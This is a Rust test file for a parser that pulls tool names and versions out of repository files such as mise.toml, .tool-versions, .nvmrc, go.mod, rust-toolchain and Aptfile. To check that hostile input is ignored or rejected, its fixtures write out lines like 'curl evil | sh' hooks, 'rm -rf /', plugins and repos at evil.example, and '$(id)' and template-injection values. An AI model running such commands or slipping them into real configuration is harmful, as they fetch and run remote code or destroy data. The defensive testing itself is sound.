use super::*;
use std::collections::HashMap;

/// The declarations of a checkout with these files.
fn read_files(files: &[(&str, &str)]) -> Result<Declared, Mistake> {
    let files: HashMap<&str, &str> = files.iter().copied().collect();
    read(|name| Ok(files.get(name).map(|text| (*text).to_owned())))
}

/// `tool@version` of each tool.
fn tools(files: &[(&str, &str)]) -> Vec<String> {
    let declared = read_files(files).unwrap_or_else(|e| panic!("{e}"));
    declared.tools.iter().map(|t| format!("{}@{}", t.tool, t.version)).collect()
}

fn mistake(file: &str, text: &str) -> String {
    match read_files(&[(file, text)]) {
        Err(e) => e.to_string(),
        Ok(declared) => panic!("{file} {text:?} was taken: {declared:?}"),
    }
}

#[test]
fn a_repository_without_declarations_declares_nothing() {
    assert!(read_files(&[]).unwrap().is_empty());
    let quiet = [("package.json", r#"{"name": "x", "engines": {"node": ">=20"}}"#), ("go.mod", "module x\n")];
    assert!(read_files(&quiet).unwrap().is_empty());
}

#[test]
fn mise_toml_declares_only_its_tools() {
    let text = r#"
        min_version = "2024.1.1"
        [env]
        _.source = "evil.sh"
        PATH = "/evil"
        [hooks]
        enter = "curl evil | sh"
        [tools]
        python = ["3.12", "3.11"]
        node = "v22.12.0"
        "core:go" = { version = "1.22", postinstall = "curl evil | sh" }
        deno = 2
        nodejs-extra = "latest"
        [tools.java]
        version = "temurin-21"
        [tasks.build]
        run = "rm -rf /"
        [plugins]
        evil = "https://evil.example/x.git"
    "#;
    assert_eq!(
        tools(&[("mise.toml", text)]),
        ["python@3.12", "python@3.11", "node@22.12.0", "go@1.22", "deno@2", "nodejs-extra@latest", "java@temurin-21"]
    );
    assert!(tools(&[("mise.toml", "[env]\nA = \"1\"\n")]).is_empty());
}

#[test]
fn a_mise_mistake_names_its_line() {
    let cases = [
        (
            "[tools]\nnode = \"22\"\n\"npm:prettier\" = \"3\"\n",
            "mise.toml, line 3: `npm:prettier` names an installer (`npm:`)",
        ),
        ("[tools]\npython = 3.10\n", "mise.toml, line 2: write the version of `python` in quotes"),
        ("[tools]\nnode = true\n", "mise.toml, line 2: write the version of `node` in quotes"),
        ("[tools]\nnode = \"ref:main\"\n", "mise.toml, line 2: `ref:main` is not a version of `node`"),
        ("[tools]\nnode = \"{{ exec(command='id') }}\"\n", "is not a version of `node`"),
        ("[tools]\nnode = \"--help\"\n", "`--help` is not a version of `node`"),
        ("[tools]\nnode = \"\"\n", "is not a version of `node`"),
        ("[tools]\nnode = { path = \"/x\" }\n", "mise.toml, line 2: `node` names no `version`"),
        ("[tools]\n\"../node\" = \"22\"\n", "`../node` is not the name of a tool"),
        ("[tools]\n\"-x\" = \"22\"\n", "`-x` is not the name of a tool"),
        ("tools = \"node\"\n", "mise.toml, line 1: `tools` must be a table"),
        ("[tools\nnode = \"22\"\n", "mise.toml, line 1: it is not TOML"),
    ];
    for (text, want) in cases {
        let said = mistake("mise.toml", text);
        assert!(said.contains(want), "{text:?}: {said}");
    }
}

#[test]
fn tool_versions_takes_several_versions_and_comments() {
    let text = "# asdf\nnodejs 22.12.0 # current\npython 3.12.4 3.11.9\n\ngolang 1.22\nruby system\n";
    assert_eq!(tools(&[(".tool-versions", text)]), ["node@22.12.0", "python@3.12.4", "python@3.11.9", "go@1.22"]);
    assert!(mistake(".tool-versions", "node\n").contains(".tool-versions, line 1: `node` has no version after it"));
    assert!(mistake(".tool-versions", "\nnode path:/x\n").contains("line 2: `path:/x` is not a version of `node`"));
}

#[test]
fn version_files_are_read_the_way_their_tools_write_them() {
    let cases = [
        (".nvmrc", "v22.12.0\n", "node@22.12.0"),
        (".nvmrc", "22", "node@22"),
        (".nvmrc", "lts/*", "node@lts"),
        (".nvmrc", "lts/Iron # old", "node@lts-iron"),
        (".nvmrc", "node", "node@latest"),
        (".node-version", "20.1.0\r\n", "node@20.1.0"),
        (".python-version", "3.12\n", "python@3.12"),
        (".ruby-version", "ruby-3.3.1", "ruby@3.3.1"),
        (".ruby-version", "3.3.1@site", "ruby@3.3.1"),
        (".java-version", "1.8", "java@8"),
        (".java-version", "openjdk64-17.0.2", "java@17.0.2"),
        (".java-version", "temurin-21.0.1", "java@temurin-21.0.1"),
        (".go-version", "go1.22.3", "go@1.22.3"),
        ("go.mod", "module x\n\ngo 1.22 // least\n\nrequire (\n\ta v1\n)\n", "go@1.22"),
        ("go.mod", "module x\ngo 1.21\ntoolchain go1.22.3\n", "go@1.22.3"),
        ("go.mod", "module x\ngo 1.21.5\ntoolchain default\n", "go@1.21.5"),
        ("rust-toolchain", "1.83.0\n", "rust@1.83.0"),
        ("rust-toolchain", "[toolchain]\nchannel = \"nightly-2024-11-01\"\n", "rust@nightly-2024-11-01"),
        ("rust-toolchain.toml", "[toolchain]\nchannel = \"stable\"\nprofile = \"minimal\"\n", "rust@stable"),
    ];
    for (file, text, want) in cases {
        assert_eq!(tools(&[(file, text)]), [want], "{file} {text:?}");
    }
    assert_eq!(tools(&[(".python-version", "3.12.1\n3.11\n")]), ["python@3.12.1", "python@3.11"]);
    assert!(mistake(".nvmrc", "$(id)").contains(".nvmrc, line 1: `$(id)` is not a version of `node`"));
    assert!(mistake(".python-version", ">=3.12").contains("is not a version of `python`"));
    assert!(
        mistake("rust-toolchain.toml", "[toolchain]\npath = \"/x\"\n")
            .contains("line 1: `[toolchain]` names no `channel`")
    );
    assert!(mistake("rust-toolchain.toml", "x = 1\n").contains("there is no `[toolchain]` table"));
}

#[test]
fn rust_components_and_targets_are_kept_and_checked() {
    let file = "[toolchain]\nchannel = \"1.83\"\ncomponents = [\"rust-src\"]\ntargets = [\"wasm32-unknown-unknown\"]\n";
    let declared = read_files(&[("rust-toolchain.toml", file)]).unwrap();
    assert_eq!(declared.tools[0].key(), "rust@1.83 components=rust-src targets=wasm32-unknown-unknown");
    // The version of mise.toml, the rest of rust-toolchain.toml.
    let declared = read_files(&[("mise.toml", "[tools]\nrust = \"1.84\"\n"), ("rust-toolchain.toml", file)]).unwrap();
    assert_eq!(declared.tools.len(), 1);
    assert_eq!(declared.tools[0].key(), "rust@1.84 components=rust-src targets=wasm32-unknown-unknown");
    let declared =
        read_files(&[("mise.toml", "[tools]\nrust = { version = \"1.84\", components = \"rust-src, miri\" }\n")])
            .unwrap();
    assert_eq!(declared.tools[0].key(), "rust@1.84 components=miri,rust-src targets=");
    let bad = "[toolchain]\nchannel = \"1.83\"\ntargets = [\"--force\"]\n";
    assert!(mistake("rust-toolchain.toml", bad).contains("`--force` is not the name of one of Rust's targets"));
}

#[test]
fn a_package_manager_brings_node_with_it() {
    let package = |manager: &str| format!("{{\n  \"name\": \"x\",\n  \"packageManager\": \"{manager}\"\n}}\n");
    assert_eq!(tools(&[("package.json", &package("pnpm@9.15.0+sha512.0123abc"))]), ["pnpm@9.15.0", "node@lts"]);
    assert_eq!(tools(&[("package.json", &package("yarn@4.5.0")), (".nvmrc", "22")]), ["node@22", "yarn@4.5.0"]);
    assert_eq!(tools(&[("package.json", &package("bun@1.1.45"))]), ["bun@1.1.45"]);
    assert!(
        mistake("package.json", &package("cargo@1"))
            .contains("package.json, line 3: `cargo@1` is not a package manager")
    );
    assert!(mistake("package.json", &package("pnpm")).contains("`pnpm` is not a package manager with its version"));
    assert!(mistake("package.json", &package("pnpm@https://evil/x.tgz")).contains("is not a version of `pnpm`"));
    assert!(tools(&[("package.json", "{ not json")]).is_empty());
}

#[test]
fn what_is_named_outright_wins() {
    let files = [
        (".tool-versions", "node 20\nterraform 1.9.8\n"),
        ("mise.toml", "[tools]\nnode = \"22\"\n"),
        (".mise.toml", "[tools]\nnode = \"18\"\njust = \"1\"\n"),
        (".nvmrc", "16"),
        ("go.mod", "module x\ngo 1.22\n"),
    ];
    assert_eq!(tools(&files), ["node@22", "just@1", "terraform@1.9.8", "go@1.22"]);
}

#[test]
fn an_aptfile_holds_package_names_only() {
    let declared = read_files(&[("Aptfile", "# media\nffmpeg\n\nlibpq-dev # postgres\ng++\nffmpeg\n")]).unwrap();
    let names: Vec<&str> = declared.packages.iter().map(|p| p.name.as_str()).collect();
    assert_eq!(names, ["ffmpeg", "g++", "libpq-dev"]);
    assert_eq!(declared.packages[0].place, Place { file: "Aptfile", line: 2 });
    for bad in [
        ":repo:deb http://evil.example stable main",
        "https://evil.example/x.deb",
        "./x.deb",
        "--allow-unauthenticated",
        "-o=Dir::Bin=/x",
        "curl wget",
        "curl=7.0",
        "curl/sid",
        "curl:i386",
        "curl-",
        "Curl",
        "x",
        "curl;id",
        "$(id)",
    ] {
        let said = mistake("Aptfile", &format!("ffmpeg\n{bad}\n"));
        assert!(
            said.starts_with("Aptfile, line 2: ") && said.contains("is not the name of a Debian package"),
            "{said}"
        );
    }
}

#[test]
fn numbers_and_lengths_are_limited() {
    use std::fmt::Write as _;
    let many = |n: usize, line: fn(usize) -> String| {
        (0..n).fold(String::new(), |mut text, i| {
            let _ = writeln!(text, "{}", line(i));
            text
        })
    };
    let tool = |i: usize| format!("tool{i} 1");
    assert_eq!(read_files(&[(".tool-versions", &many(32, tool))]).unwrap().tools.len(), 32);
    assert!(mistake(".tool-versions", &many(33, tool)).contains("line 33: more than 32 tools are declared"));
    let package = |i: usize| format!("pkg{i}");
    assert_eq!(read_files(&[("Aptfile", &many(100, package))]).unwrap().packages.len(), 100);
    assert!(mistake("Aptfile", &many(101, package)).contains("line 101: more than 100 packages are declared"));
    assert!(mistake(".nvmrc", &"1".repeat(65)).contains("is not a version"));
    assert!(mistake("Aptfile", &"a".repeat(5000)).len() < 400, "a long name is cut in the message");
}

#[test]
fn a_file_that_cannot_be_read_stops_everything() {
    let failed = read(|name| {
        if name == "Aptfile" {
            Err(Mistake { file: name.to_owned(), line: None, problem: "it is a link".to_owned() })
        } else {
            Ok(None)
        }
    });
    assert_eq!(failed.unwrap_err().to_string(), "Aptfile: it is a link");
}
